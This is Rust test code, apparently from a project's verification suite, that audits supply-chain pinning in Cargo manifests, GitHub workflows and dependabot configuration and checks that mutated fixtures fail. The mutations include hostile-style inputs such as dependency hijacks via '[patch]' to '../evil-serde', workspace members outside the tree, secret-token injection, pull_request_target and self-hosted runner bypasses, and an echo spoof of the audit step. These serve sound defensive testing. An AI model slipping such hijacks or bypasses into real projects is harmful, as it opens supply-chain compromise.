            [] => errs.push(format!("root Cargo.toml missing `{key} = true`")),
            other => errs.push(format!(
                "root Cargo.toml weakens or duplicates `{key}` ({other:?}, expected single boolean `true`)"
            )),
        }
    }
    for hdr in &root_doc.headers {
        if let Some(first) = hdr.path.first().map(String::as_str) {
            if matches!(first, "patch" | "replace")
                || DEP_TABLES.contains(&first)
                || first == "target"
            {
                errs.push(format!(
                    "root Cargo.toml:{}: disallowed root table `[{}]`",
                    hdr.line, hdr.raw_name
                ));
            }
        }
    }
    for ent in &root_doc.entries {
        if let Some(first) = ent.full_path.first().map(String::as_str) {
            if matches!(first, "patch" | "replace")
                || DEP_TABLES.contains(&first)
                || first == "target"
            {
                errs.push(format!(
                    "root Cargo.toml:{}: disallowed root key `{}`",
                    ent.line,
                    ent.full_path.join(".")
                ));
            }
            if first == "profile"
                && ent.full_path.len() == 3
                && matches!(
                    ent.full_path[2].as_str(),
                    "overflow-checks" | "debug-assertions"
                )
                && ent.value == "false"
            {
                errs.push(format!(
                    "root Cargo.toml:{}: `{}` must not be disabled in `[profile.{}]`",
                    ent.line, ent.full_path[2], ent.full_path[1]
                ));
            }
        }
    }

    let expected_members: BTreeSet<&str> = EXPECTED_MEMBERS.into_iter().collect();
    let mut git_decls: Vec<(String, Option<String>, Option<String>)> = Vec::new();
    let mut ws_deps: BTreeMap<String, Vec<&FlatTomlEntry>> = BTreeMap::new();
    for ent in &root_doc.entries {
        if ent.full_path.len() >= 3
            && ent.full_path[0] == "workspace"
            && ent.full_path[1] == "dependencies"
        {
            ws_deps
                .entry(ent.full_path[2].clone())
                .or_default()
                .push(ent);
        }
    }
    for (dep_name, entries) in &ws_deps {
        let mut version_val: Option<String> = None;
        let mut git_val: Option<String> = None;
        let mut tag_val: Option<String> = None;
        let mut rev_val: Option<String> = None;
        let mut path_val: Option<String> = None;
        let mut features_val: Option<(usize, String)> = None;
        let mut default_features_val: Option<(usize, String)> = None;

        for ent in entries {
            if ent.full_path.len() == 3 {
                match unquote_toml_string(&ent.value) {
                    Some(v) => version_val = Some(v),
                    None => errs.push(format!(
                        "root Cargo.toml:{}: `[workspace.dependencies].{dep_name}` scalar must be a version string",
                        ent.line
                    )),
                }
            } else if ent.full_path.len() == 4 {
                let sub = ent.full_path[3].as_str();
                match sub {
                    "version" => version_val = unquote_toml_string(&ent.value),
                    "git" => git_val = unquote_toml_string(&ent.value),
                    "tag" => tag_val = unquote_toml_string(&ent.value),
                    "rev" => rev_val = unquote_toml_string(&ent.value),
                    "path" => path_val = unquote_toml_string(&ent.value),
                    "branch" => errs.push(format!(
                        "root Cargo.toml:{}: `[workspace.dependencies].{dep_name}` uses mutable git `branch = {}` (pin `tag` or 40-hex `rev`)",
                        ent.line, ent.value
                    )),
                    "registry" | "registry-index" => errs.push(format!(
                        "root Cargo.toml:{}: `[workspace.dependencies].{dep_name}` uses disallowed `{sub}` override",
                        ent.line
                    )),
                    "features" => {
                        if features_val.replace((ent.line, ent.value.clone())).is_some() {
                            errs.push(format!(
                                "root Cargo.toml:{}: `[workspace.dependencies].{dep_name}` has duplicate `features`",
                                ent.line
                            ));
                        }
                    }
                    "default-features" => {
                        if default_features_val
                            .replace((ent.line, ent.value.clone()))
                            .is_some()
                        {
                            errs.push(format!(
                                "root Cargo.toml:{}: `[workspace.dependencies].{dep_name}` has duplicate `default-features`",
                                ent.line
                            ));
                        }
                    }
                    "package" => {}
                    other => errs.push(format!(
                        "root Cargo.toml:{}: `[workspace.dependencies].{dep_name}` has unexpected key `{other}`",
                        ent.line
                    )),
                }
            } else {
                errs.push(format!(
                    "root Cargo.toml:{}: `[workspace.dependencies].{dep_name}` has unsupported nested path `{}`",
                    ent.line,
                    ent.full_path.join(".")
                ));
            }
        }

        if let Some(git_url) = &git_val {
            if git_url.trim().is_empty() {
                errs.push(format!(
                    "root Cargo.toml: git dependency `{dep_name}` has empty URL"
                ));
            }
            match (&tag_val, &rev_val) {
                (Some(t), None) if !t.trim().is_empty() => {}
                (None, Some(r)) if is_lower_hex_40(r) => {}
                (Some(_), Some(_)) => errs.push(format!(
                    "root Cargo.toml: git dependency `{dep_name}` must not specify both `tag` and `rev`"
                )),
                _ => errs.push(format!(
                    "root Cargo.toml: git dependency `{dep_name}` must pin an immutable `tag` or 40-hex `rev`"
                )),
            }
            git_decls.push((git_url.clone(), tag_val.clone(), rev_val.clone()));
        } else if let Some(p) = &path_val {
            let expected_rel = format!("crates/{dep_name}");
            if p.contains("..")
                || p.contains('\\')
                || Path::new(p).is_absolute()
                || p != &expected_rel
                || !expected_members.contains(dep_name.as_str())
            {
                errs.push(format!(
                    "root Cargo.toml: path dependency `{dep_name}` (`path = \"{p}\"`) must stay within workspace member `{expected_rel}`"
                ));
            }
        } else {
            match &version_val {
                Some(v) if !v.trim().is_empty() && !v.contains('*') => {}
                other => errs.push(format!(
                    "root Cargo.toml: `[workspace.dependencies].{dep_name}` must pin explicit non-wildcard version (got {other:?})"
                )),
            }
        }
        let (expect_default_features, expect_feats) = expected_ws_dep_features(dep_name);
        let actual_default_features = match &default_features_val {
            None => Some(true),
            Some((_, v)) if v == "true" => Some(true),
            Some((_, v)) if v == "false" => Some(false),
            Some((ln, v)) => {
                errs.push(format!(
                    "root Cargo.toml:{ln}: `[workspace.dependencies].{dep_name}` `default-features` must be boolean literal (got `{v}`)"
                ));
                None
            }
        };
        if let Some(actual_df) = actual_default_features {
            if actual_df != expect_default_features {
                errs.push(format!(
                    "root Cargo.toml: `[workspace.dependencies].{dep_name}` `default-features` must be `{expect_default_features}` (got `{actual_df}`)"
                ));
            }
        }
        let actual_feats: Option<Vec<String>> = match &features_val {
            None => Some(Vec::new()),
            Some((ln, raw_arr)) => match parse_toml_string_array(raw_arr) {
                Some(mut arr) => {
                    let orig_len = arr.len();
                    arr.sort();
                    arr.dedup();
                    if arr.len() != orig_len {
                        errs.push(format!(
                            "root Cargo.toml:{ln}: `[workspace.dependencies].{dep_name}` contains duplicate features"
                        ));
                    }
                    Some(arr)
                }
                None => {
                    errs.push(format!(
                        "root Cargo.toml:{ln}: `[workspace.dependencies].{dep_name}` `features` must be a string array"
                    ));
                    None
                }
            },
        };
        if let Some(actual_f) = actual_feats {
            let actual_refs: Vec<&str> = actual_f.iter().map(String::as_str).collect();
            if actual_refs.as_slice() != expect_feats {
                errs.push(format!(
                    "root Cargo.toml: `[workspace.dependencies].{dep_name}` features `{actual_refs:?}` must match exact unified set `{expect_feats:?}`"
                ));
            }
        }
    }
    audit_root_lock(root, &git_decls, &mut errs);
    let mut seen_members = BTreeSet::new();
    if let Ok(rd) = fs::read_dir(root.join("crates")) {
        for ent in rd.flatten() {
            let dir = ent.path();
            if !dir.is_dir() {
                continue;
            }
            let cname = dir.file_name().unwrap().to_string_lossy().to_string();
            seen_members.insert(cname.clone());
            if dir.join("Cargo.lock").exists() {
                errs.push(format!("dead member lockfile: crates/{cname}/Cargo.lock"));
            }
            audit_cargo_config(
                &dir.join(".cargo/config"),
                &format!("crates/{cname}/.cargo/config"),
                &mut errs,
            );
            audit_cargo_config(
                &dir.join(".cargo/config.toml"),
                &format!("crates/{cname}/.cargo/config.toml"),
                &mut errs,
            );

            let mtext = fs::read_to_string(dir.join("Cargo.toml")).unwrap_or_default();
            let doc = parse_toml_doc(&mtext);
            for pe in &doc.parse_errors {
                errs.push(format!("crates/{cname}/Cargo.toml TOML parse error: {pe}"));
            }

            for (key, display) in [
                ("publish", "publish = false"),
                ("autobins", "autobins = false"),
            ] {
                if doc_values(&doc, &["package", key]).as_slice() != ["false"] {
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml missing `{display}` in [package]"
                    ));
                }
            }
            let rv_ok = match doc_values(&doc, &["package", "rust-version"]).as_slice() {
                [raw] => unquote_toml_string(raw).as_deref() == Some("1.100"),
                _ => false,
            };
            if !rv_ok {
                errs.push(format!(
                    "crates/{cname}/Cargo.toml missing `rust-version = \"1.100\"` in [package]"
                ));
            }
            let has_lib_rs = dir.join("src/lib.rs").is_file();
            let has_main_rs = dir.join("src/main.rs").is_file();
            if has_lib_rs {
                let lib_ok = doc_has_header(&doc, &["lib"])
                    && doc_values(&doc, &["lib", "path"])
                        .first()
                        .and_then(|v| unquote_toml_string(v))
                        .as_deref()
                        == Some("src/lib.rs");
                if !lib_ok {
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml missing explicit `[lib]` pointing to `src/lib.rs`"
                    ));
                }
            }
            if has_main_rs {
                let bin_ok = doc_has_header(&doc, &["bin"])
                    && doc_values(&doc, &["bin", "path"])
                        .first()
                        .and_then(|v| unquote_toml_string(v))
                        .as_deref()
                        == Some("src/main.rs");
                if !bin_ok {
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml missing explicit `[[bin]]` pointing to `src/main.rs`"
                    ));
                }
            }
            let mut disallowed_dep_tables: BTreeSet<Vec<String>> = BTreeSet::new();
            for hdr in &doc.headers {
                let first = hdr.path.first().map(String::as_str).unwrap_or("");
                let is_patch_or_replace = matches!(first, "patch" | "replace");
                let is_target = first == "target";
                let is_nested_dep = hdr.path.len() > 1
                    && hdr
                        .path
                        .iter()
                        .any(|seg| DEP_TABLES.contains(&seg.as_str()));
                if is_patch_or_replace || is_target || is_nested_dep {
                    disallowed_dep_tables.insert(hdr.path.clone());
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml disallowed dependency table `[{}]` (normalized `{}` at line {})",
                        hdr.raw_name,
                        hdr.path.join("."),
                        hdr.line
                    ));
                }
            }

            let mut dep_groups: BTreeMap<(String, String), Vec<&FlatTomlEntry>> = BTreeMap::new();
            for entry in &doc.entries {
                if disallowed_dep_tables
                    .iter()
                    .any(|bad| entry.full_path.starts_with(bad))
                {
                    continue;
                }
                let first = entry.full_path.first().map(String::as_str).unwrap_or("");
                let is_patch_or_replace = matches!(first, "patch" | "replace");
                let starts_target = first == "target";
                let starts_dep = DEP_TABLES.contains(&first);
                let contains_dep_elsewhere = !starts_dep
                    && entry
                        .full_path
                        .iter()
                        .any(|s| DEP_TABLES.contains(&s.as_str()));
                if is_patch_or_replace || starts_target || contains_dep_elsewhere {
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml disallowed dependency table/key `{}` (`{} = {}` at line {})",
                        entry.full_path.join("."),
                        entry.raw_key,
                        entry.value,
                        entry.line
                    ));
                    continue;
                }
                if starts_dep {
                    if entry.full_path.len() != 3 {
                        errs.push(format!(
                            "crates/{cname}/Cargo.toml non-workspace dependency `{} = {}` in [{}] (line {})",
                            entry.raw_key, entry.value, entry.full_path[0], entry.line
                        ));
                    } else {
                        dep_groups
                            .entry((entry.full_path[0].clone(), entry.full_path[1].clone()))
                            .or_default()
                            .push(entry);
                    }
                }
            }

            for ((dep_table, dep_name), group_entries) in dep_groups {
                if !ws_deps.contains_key(&dep_name) {
                    let line = group_entries.first().map_or(0, |e| e.line);
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml dependency `{dep_name}` not declared in `[workspace.dependencies]` (line {line})"
                    ));
                }
                let mut saw_ws_true = false;
                let mut invalid_subkey = false;
                for ge in &group_entries {
                    let subkey = ge.full_path[2].as_str();
                    if !ALLOWED_WS_DEP_SUBKEYS.contains(&subkey) {
                        invalid_subkey = true;
                        errs.push(format!(
                            "crates/{cname}/Cargo.toml non-workspace dependency `{dep_name}` has disallowed key `{subkey} = {}` in [{dep_table}] (line {})",
                            ge.value, ge.line
                        ));
                    } else if subkey == "workspace" {
                        if ge.value == "true" {
                            saw_ws_true = true;
                        } else {
                            invalid_subkey = true;
                            errs.push(format!(
                                "crates/{cname}/Cargo.toml non-workspace dependency `{dep_name}` must set boolean `workspace = true` (got `{}` at line {})",
                                ge.value, ge.line
                            ));
                        }
                    }
                }
                if !saw_ws_true && !invalid_subkey {
                    let line = group_entries.first().map_or(0, |e| e.line);
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml non-workspace dependency `{dep_name}` missing `workspace = true` in [{dep_table}] (line {line})"
                    ));
                }
            }
        }
    }
    for exp in expected_members {
        if !seen_members.contains(exp) {
            errs.push(format!("missing expected member crate `{exp}`"));
        }
    }

    errs
}

fn copy_fixture(src_root: &Path, dst_root: &Path) {
    let _ = fs::remove_dir_all(dst_root);
    for rel in [
        "Cargo.toml",
        "Cargo.lock",
        "rust-toolchain.toml",
        ".github/dependabot.yml",
        ".github/workflows/ci.yml",
        ".github/workflows/gpu-parity.yml",
    ] {
        let s = src_root.join(rel);
        let d = dst_root.join(rel);
        fs::create_dir_all(d.parent().unwrap()).unwrap();
        fs::copy(s, d).unwrap();
    }
    for c in EXPECTED_MEMBERS {
        let sdir = src_root.join("crates").join(c);
        let ddir = dst_root.join("crates").join(c);
        fs::create_dir_all(ddir.join("src")).unwrap();
        fs::copy(sdir.join("Cargo.toml"), ddir.join("Cargo.toml")).unwrap();
        if sdir.join("src/lib.rs").is_file() {
            fs::write(ddir.join("src/lib.rs"), "").unwrap();
        }
        if sdir.join("src/main.rs").is_file() {
            fs::write(ddir.join("src/main.rs"), "fn main() {}\n").unwrap();
        }
    }
}

#[test]
fn inv10_supply_chain_pinning_positive_and_negative_controls() {
    let real_root = workspace_root();

    let errs = audit_supply_chain(&real_root);
    assert!(
        errs.is_empty(),
        "workspace root failed supply-chain audit: {errs:#?}"
    );

    let tmp_base =
        std::env::temp_dir().join(format!("klaw_verify_sc_inv10_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp_base);

    // POS 1: 워크플로 가변 태그(`@v4`), 인용/공백/flow/anchor `uses:`, 미고정 `container`/`services` 이미지 차단
    let p1 = tmp_base.join("pos_workflow_pins");
    copy_fixture(&real_root, &p1);
    let gpu_original =
        fs::read_to_string(real_root.join(".github/workflows/gpu-parity.yml")).unwrap();
    for bump in [None, Some("0123456789abcdef0123456789abcdef01234567")] {
        let gpu_wf = match bump {
            Some(sha) => retag_action(&gpu_original, "actions/checkout", sha)
                .expect("gpu-parity.yml must contain actions/checkout"),
            None => gpu_original.clone(),
        };
        fs::write(p1.join(".github/workflows/gpu-parity.yml"), &gpu_wf).unwrap();
        let clean = audit_supply_chain(&p1);
        assert!(
            clean.is_empty(),
            "SHA-bumped workflow fixture must pass audit before mutation: {clean:#?}"
        );
        let mutated = retag_action(&gpu_wf, "actions/checkout", "v4")
            .expect("actions/checkout uses step must be retaggable");
        assert_ne!(mutated, gpu_wf);
        fs::write(p1.join(".github/workflows/gpu-parity.yml"), &mutated).unwrap();
        assert!(
            audit_supply_chain(&p1)
                .iter()
                .any(|e| e.contains("unpinned action")),
            "mutable action tag must be rejected"
        );
    }
    for uses_variant in [
        "      - \"uses\": actions/checkout@v4\n",
        "      - uses : actions/checkout@v4\n",
        "      - {uses: actions/checkout@v4}\n",
        "      - &s {uses: actions/checkout@v4}\n",
    ] {
        fs::write(
            p1.join(".github/workflows/gpu-parity.yml"),
            format!("{gpu_original}\n{uses_variant}"),
        )
        .unwrap();
        let eu = audit_supply_chain(&p1);
        assert!(
            !eu.is_empty(),
            "non-canonical / unpinned uses variant `{uses_variant}` must be rejected"
        );
    }
    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    for bad_img in [
        ci_original.replacen(
            "    runs-on: ubuntu-latest\n",
            "    runs-on: ubuntu-latest\n    container: ubuntu:24.04\n",
            1,
        ),
        ci_original.replacen(
            "    runs-on: ubuntu-latest\n",
            "    runs-on: ubuntu-latest\n    services:\n      redis:\n        image: redis:7\n",
            1,
        ),
    ] {
        assert_ne!(bad_img, ci_original);
        fs::write(p1.join(".github/workflows/gpu-parity.yml"), &gpu_original).unwrap();
        fs::write(p1.join(".github/workflows/ci.yml"), &bad_img).unwrap();
        let ei = audit_supply_chain(&p1);
        assert!(
            ei.iter()
                .any(|e| e.contains("unpinned container/service image")),
            "unpinned container/service image must be rejected: {ei:#?}"
        );
    }
    let pinned_img = ci_original.replacen(
        "    runs-on: ubuntu-latest\n",
        "    runs-on: ubuntu-latest\n    container: ubuntu@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n",
        1,
    );
    fs::write(p1.join(".github/workflows/ci.yml"), &pinned_img).unwrap();
    let ei_ok = audit_supply_chain(&p1);
    assert!(
        ei_ok.is_empty(),
        "digest-pinned container image must pass audit: {ei_ok:#?}"
    );

    // POS 2: `permissions: contents: read` 누락, job-level 재정의, `persist-credentials: false` 누락,
    //        및 `gpu-parity.yml` `pull_request` 트리거 유입 차단
    let p2 = tmp_base.join("pos_perms_and_self_hosted");
    copy_fixture(&real_root, &p2);
    let ci_no_perm = ci_original.replacen("permissions:\n  contents: read\n", "", 1);
    assert_ne!(ci_no_perm, ci_original);
    fs::write(p2.join(".github/workflows/ci.yml"), ci_no_perm).unwrap();
    assert!(
        audit_supply_chain(&p2)
            .iter()
            .any(|e| e.contains("permissions")),
        "missing permissions block must be rejected"
    );
    for job_perm in [
        "  check:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: write\n",
        "  check:\n    runs-on: ubuntu-latest\n    permissions: write-all\n",
        "  check:\n    runs-on: ubuntu-latest\n    \"permissions\": write-all\n",
        "  check:\n    runs-on: ubuntu-latest\n    'permissions': write-all\n",
        "  check:\n    runs-on: ubuntu-latest\n    permissions : write-all\n",
        "  check:\n    runs-on: ubuntu-latest\n    \"permissions\" : { contents: write }\n",
    ] {
        let mutated = ci_original.replacen("  check:\n    runs-on: ubuntu-latest\n", job_perm, 1);
        assert_ne!(mutated, ci_original);
        fs::write(p2.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let ep = audit_supply_chain(&p2);
        assert!(
            ep.iter()
                .any(|e| e.contains("ci.yml") && e.contains("job-level permissions")),
            "job-level permissions override `{job_perm}` must be rejected: {ep:#?}"
        );
    }
    fs::write(p2.join(".github/workflows/ci.yml"), &ci_original).unwrap();

    let gpu_no_persist = gpu_original.replacen(
        "        with:\n          persist-credentials: false\n",
        "",
        1,
    );
    assert_ne!(gpu_no_persist, gpu_original);
    fs::write(p2.join(".github/workflows/gpu-parity.yml"), &gpu_no_persist).unwrap();
    let epc = audit_supply_chain(&p2);
    assert!(
        epc.iter()
            .any(|e| e.contains("gpu-parity.yml") && e.contains("persist-credentials: false")),
        "missing `persist-credentials: false` on self-hosted checkout must be rejected: {epc:#?}"
    );

    let gpu_with_pr = gpu_original.replacen(
        "on:\n  push:\n",
        "on:\n  pull_request:\n    branches: [develop, main]\n  push:\n",
        1,
    );
    assert_ne!(gpu_with_pr, gpu_original);
    fs::write(p2.join(".github/workflows/gpu-parity.yml"), &gpu_with_pr).unwrap();
    let epr = audit_supply_chain(&p2);
    assert!(
        epr.iter()
            .any(|e| e.contains("gpu-parity.yml") && e.contains("pull_request")),
        "`pull_request` trigger on self-hosted gpu-parity.yml must be rejected: {epr:#?}"
    );
    fs::write(p2.join(".github/workflows/gpu-parity.yml"), &gpu_original).unwrap();

    // validNB-1: `klaw-gov` echo/주석 부분 문자열 공허 통과 차단
    let ci_echo_gov = ci_original
        .replacen(
            "--rev 279ada60fc04653824f82a2191eab00d3f2f5e2d",
            "--tag v0.1.0",
            1,
        )
        .replacen(
            "klaw-gov supply-chain-check --root .",
            "echo \"klaw-gov supply-chain-check\" # klaw-gov --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d --locked",
            1,
        );
    assert_ne!(ci_echo_gov, ci_original);
    fs::write(p2.join(".github/workflows/ci.yml"), &ci_echo_gov).unwrap();
    let e_gov = audit_supply_chain(&p2);
    assert!(
        e_gov.iter().any(|e| e.contains("klaw-gov"))
            && e_gov.iter().any(|e| e.contains("supply-chain-check")),
        "echo/comment klaw-gov spoof + mutable --tag must fail both install and execution checks: {e_gov:#?}"
    );
    fs::write(p2.join(".github/workflows/ci.yml"), &ci_original).unwrap();

    // validNB-2: matrix self-hosted + pull_request, pull_request_target, secrets.* 참조 차단
    let matrix_self_hosted_wf = "name: MatrixBypass\non:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  t:\n    strategy:\n      matrix:\n        os: [self-hosted]\n    runs-on: ${{ matrix.os }}\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n";
    fs::write(
        p2.join(".github/workflows/matrix-bypass.yml"),
        matrix_self_hosted_wf,
    )
    .unwrap();
    let e_mat = audit_supply_chain(&p2);
    fs::remove_file(p2.join(".github/workflows/matrix-bypass.yml")).unwrap();
    assert!(
        e_mat
            .iter()
            .any(|e| e.contains("matrix-bypass.yml") && e.contains("self-hosted")),
        "matrix self-hosted + pull_request workflow must be rejected: {e_mat:#?}"
    );

    let ci_prt = ci_original.replacen("  pull_request:\n", "  pull_request_target:\n", 1);
    assert_ne!(ci_prt, ci_original);
    fs::write(p2.join(".github/workflows/ci.yml"), &ci_prt).unwrap();
    let e_prt = audit_supply_chain(&p2);
    assert!(
        e_prt
            .iter()
            .any(|e| e.contains("ci.yml") && e.contains("pull_request_target")),
        "`pull_request_target` in ci.yml must be rejected: {e_prt:#?}"
    );

    let ci_secret_tok = ci_original.replacen(
        "          persist-credentials: false\n",
        "          persist-credentials: false\n          token: ${{ secrets.MY_TOKEN }}\n",
        1,
    );
    assert_ne!(ci_secret_tok, ci_original);
    fs::write(p2.join(".github/workflows/ci.yml"), &ci_secret_tok).unwrap();
    let e_sec = audit_supply_chain(&p2);
    assert!(
        e_sec.iter().any(|e| e.contains("secrets.")),
        "`secrets.*` reference in workflow must be rejected: {e_sec:#?}"
    );
    fs::write(p2.join(".github/workflows/ci.yml"), &ci_original).unwrap();

    // POS 3: dependabot.yml 미허용 키 fail-closed, 주석 우회 차단, target-branch 고정 및 허용 한도 통과
    let p3 = tmp_base.join("pos_bad_dependabot");
    copy_fixture(&real_root, &p3);
    let dep = fs::read_to_string(p3.join(".github/dependabot.yml")).unwrap();
    for bad_dep in [
        dep.replacen("target-branch: \"develop\"", "target-branch: \"main\"", 1),
        dep.replacen(
            "    target-branch: \"develop\"\n",
            "    target-branch: \"main\"\n    target-branch: \"develop\"\n",
            1,
        ),
        format!("{dep}    insecure-external-code-execution: \"allow\"\n"),
        format!("registries:\n  private:\n    type: cargo-registry\n{dep}"),
        format!("{dep}    auto-merge: true\n"),
    ] {
        fs::write(p3.join(".github/dependabot.yml"), &bad_dep).unwrap();
        let ed = audit_supply_chain(&p3);
        assert!(
            ed.iter().any(|e| e.contains("dependabot.yml")),
            "disallowed dependabot mutation must be rejected: {ed:#?}"
        );
    }
    for (target_line, commented_line) in [
        (
            "  - package-ecosystem: \"cargo\"",
            "  # - package-ecosystem: \"cargo\"",
        ),
        (
            "  - package-ecosystem: \"github-actions\"",
            "  # - package-ecosystem: \"github-actions\"",
        ),
        ("      rustcrypto-digest:", "      # rustcrypto-digest:"),
        ("          - \"sha2\"", "          # - \"sha2\""),
        ("          - \"md-5\"", "          # - \"md-5\""),
        ("version: 2", "# version: 2"),
    ] {
        let mutated = dep.replacen(target_line, commented_line, 1);
        assert_ne!(mutated, dep);
        fs::write(p3.join(".github/dependabot.yml"), &mutated).unwrap();
        let ed = audit_supply_chain(&p3);
        assert!(
            ed.iter().any(|e| e.contains("dependabot.yml")),
            "commented-out dependabot line `{target_line}` must fail audit: {ed:#?}"
        );
    }
    // 1..=10 안의 다른 limit 값으로 바꿔도 통과해야 함. 현재 값이 3이면 2로, 아니면 3으로
    // 바꿔 그룹핑으로 limit 이 이미 3인 dependabot.yml 에서도 변이가 no-op 이 되지 않게 한다.
    let (limit_from, limit_to) = if dep.contains("open-pull-requests-limit: 3") {
        ("open-pull-requests-limit: 3", "open-pull-requests-limit: 2")
    } else {
        ("open-pull-requests-limit: 5", "open-pull-requests-limit: 3")
    };
    let dep_limit_3 = dep.replace(limit_from, limit_to);
    assert_ne!(dep_limit_3, dep);
    fs::write(p3.join(".github/dependabot.yml"), &dep_limit_3).unwrap();
    let e_limit_ok = audit_supply_chain(&p3);
    assert!(
        e_limit_ok.is_empty(),
        "allowed open-pull-requests-limit within 1..=10 must pass audit: {e_limit_ok:#?}"
    );

    // POS 3b (klaw-spec#45): extended allowlist keys (schedule day/time/timezone,
    // groups update-types minor/patch, ignore dependency-name klaw-*/ksem-*)
    // pass; every disallowed variant fails closed.
    let extended_dep: &str = concat!(
        "version: 2\n",
        "updates:\n",
        "  - package-ecosystem: \"cargo\"\n",
        "    directory: \"/\"\n",
        "    target-branch: \"develop\"\n",
        "    schedule:\n",
        "      interval: \"weekly\"\n",
        "      day: \"tuesday\"\n",
        "      time: \"09:00\"\n",
        "      timezone: \"Asia/Seoul\"\n",
        "    open-pull-requests-limit: 3\n",
        "    commit-message:\n",
        "      prefix: \"chore(deps)\"\n",
        "    groups:\n",
        "      rustcrypto-digest:\n",
        "        patterns:\n",
        "          - \"sha2\"\n",
        "          - \"md-5\"\n",
        "      minor-and-patch:\n",
        "        patterns:\n",
        "          - \"*\"\n",
        "        update-types:\n",
        "          - \"minor\"\n",
        "          - \"patch\"\n",
        "    ignore:\n",
        "      - dependency-name: \"klaw-*\"\n",
        "      - dependency-name: \"ksem-*\"\n",
        "  - package-ecosystem: \"github-actions\"\n",
        "    directory: \"/\"\n",
        "    target-branch: \"develop\"\n",
        "    schedule:\n",
        "      interval: \"weekly\"\n",
        "      day: \"tuesday\"\n",
        "      time: \"09:00\"\n",
        "      timezone: \"Asia/Seoul\"\n",
        "    open-pull-requests-limit: 3\n",
        "    commit-message:\n",
        "      prefix: \"ci(deps)\"\n",
        "    groups:\n",
        "      minor-and-patch:\n",
        "        patterns:\n",
        "          - \"*\"\n",
        "        update-types:\n",
        "          - \"minor\"\n",
        "          - \"patch\"\n"
    );
    let mut ext_errs = Vec::new();
    audit_dependabot(extended_dep, &mut ext_errs);
    assert!(
        ext_errs.is_empty(),
        "extended allowlist dependabot must pass audit: {ext_errs:#?}"
    );
    let ignore_block =
        "    ignore:\n      - dependency-name: \"klaw-*\"\n      - dependency-name: \"ksem-*\"\n";
    let allowlist_bad: Vec<(&str, String, &str)> = vec![
        (
            "update-types major",
            extended_dep.replacen("- \"minor\"", "- \"major\"", 1),
            "update-types",
        ),
        (
            "timezone UTC",
            extended_dep.replacen("timezone: \"Asia/Seoul\"", "timezone: \"UTC\"", 1),
            "schedule.timezone",
        ),
        (
            "time not two digit",
            extended_dep.replacen("time: \"09:00\"", "time: \"9:00\"", 1),
            "schedule.time",
        ),
        (
            "day uppercase",
            extended_dep.replacen("day: \"tuesday\"", "day: \"Tuesday\"", 1),
            "schedule.day",
        ),
        (
            "ignore bad dependency",
            extended_dep.replacen(
                "dependency-name: \"klaw-*\"",
                "dependency-name: \"other-*\"",
                1,
            ),
            "ignore.dependency-name",
        ),
        (
            "ignore extra key",
            extended_dep.replacen(
                "      - dependency-name: \"klaw-*\"\n",
                "      - dependency-name: \"klaw-*\"\n        versions: \">=1\"\n",
                1,
            ),
            "additional keys forbidden",
        ),
        (
            "ignore scalar",
            extended_dep.replacen(ignore_block, "    ignore: \"klaw-*\"\n", 1),
            "ignore",
        ),
        (
            "group without patterns",
            extended_dep.replacen(
                "      minor-and-patch:\n        patterns:\n          - \"*\"\n        update-types:\n          - \"minor\"\n          - \"patch\"\n",
                "      minor-and-patch:\n        update-types:\n          - \"minor\"\n          - \"patch\"\n",
                1,
            ),
            "has no patterns",
        ),
        (
            "unknown schedule key",
            extended_dep.replacen(
                "      timezone: \"Asia/Seoul\"\n",
                "      timezone: \"Asia/Seoul\"\n      cron: \"* * * * *\"\n",
                1,
            ),
            "unexpected schedule entry",
        ),
        (
            "unknown group key",
            extended_dep.replacen(
                "      minor-and-patch:\n",
                "      minor-and-patch:\n        exclude-patterns:\n          - \"foo\"\n",
                1,
            ),
            "unexpected group entry",
        ),
        (
            "flow update-types",
            extended_dep.replacen(
                "        update-types:\n          - \"minor\"\n          - \"patch\"\n",
                "        update-types: [\"minor\", \"patch\"]\n",
                1,
            ),
            "flow/anchor/multi-doc",
        ),
    ];
    for (label, mutated, needle) in allowlist_bad {
        assert_ne!(
            mutated.as_str(),
            extended_dep,
            "allowlist NEG `{label}` mutation must not be a no-op"
        );
        let mut e = Vec::new();
        audit_dependabot(&mutated, &mut e);
        assert!(
            e.iter().any(|x| x.contains(needle)),
            "allowlist NEG `{label}` expected `{needle}`, got {e:#?}"
        );
    }

    // POS 4: 루트 `[patch]`/`[replace]`, `.cargo/config.toml` source replacement, 가변 git `branch`,
    //        와일드카드 버전, `[profile.release]` 산술 검사 약화 차단
    let p4 = tmp_base.join("pos_root_and_cargo_config");
    copy_fixture(&real_root, &p4);
    let root_orig = fs::read_to_string(p4.join("Cargo.toml")).unwrap();
    for bad_root in [
        format!("{root_orig}\n[patch.crates-io]\nserde = {{ path = \"../evil-serde\" }}\n"),
        format!("{root_orig}\n[\"patch\".\"crates-io\"]\nserde = {{ path = \"../evil-serde\" }}\n"),
        format!("{root_orig}\n[replace]\n\"serde:1.0.0\" = {{ git = \"https://example.com/serde\", tag = \"v1\" }}\n"),
        root_orig.replacen("tag = \"v1.0.0\"", "branch = \"develop\"", 1),
        root_orig.replacen("tag = \"v1.0.0\"", "version = \"0.1\"", 1),
        root_orig.replacen("rayon = \"1\"", "rayon = \"*\"", 1),
        root_orig.replacen("overflow-checks = true", "overflow-checks = false", 1),
        root_orig.replacen("debug-assertions = true", "debug-assertions = false", 1),
        root_orig.replacen(
            "members = [\"crates/*\"]\n",
            "members = [\"crates/*\"]\nexclude = [\"crates/klaw-gpu\", \"crates/klaw-impact\"]\n",
            1,
        ),
        root_orig.replacen(
            "members = [\"crates/*\"]",
            "members = [\"crates/*\", \"../evil\"]",
            1,
        ),
        root_orig.replacen(
            "regex = { version = \"1\", features = [\"unicode-case\"] }",
            "regex = { version = \"1\", default-features = false, features = [\"unicode-case\"] }",
            1,
        ),
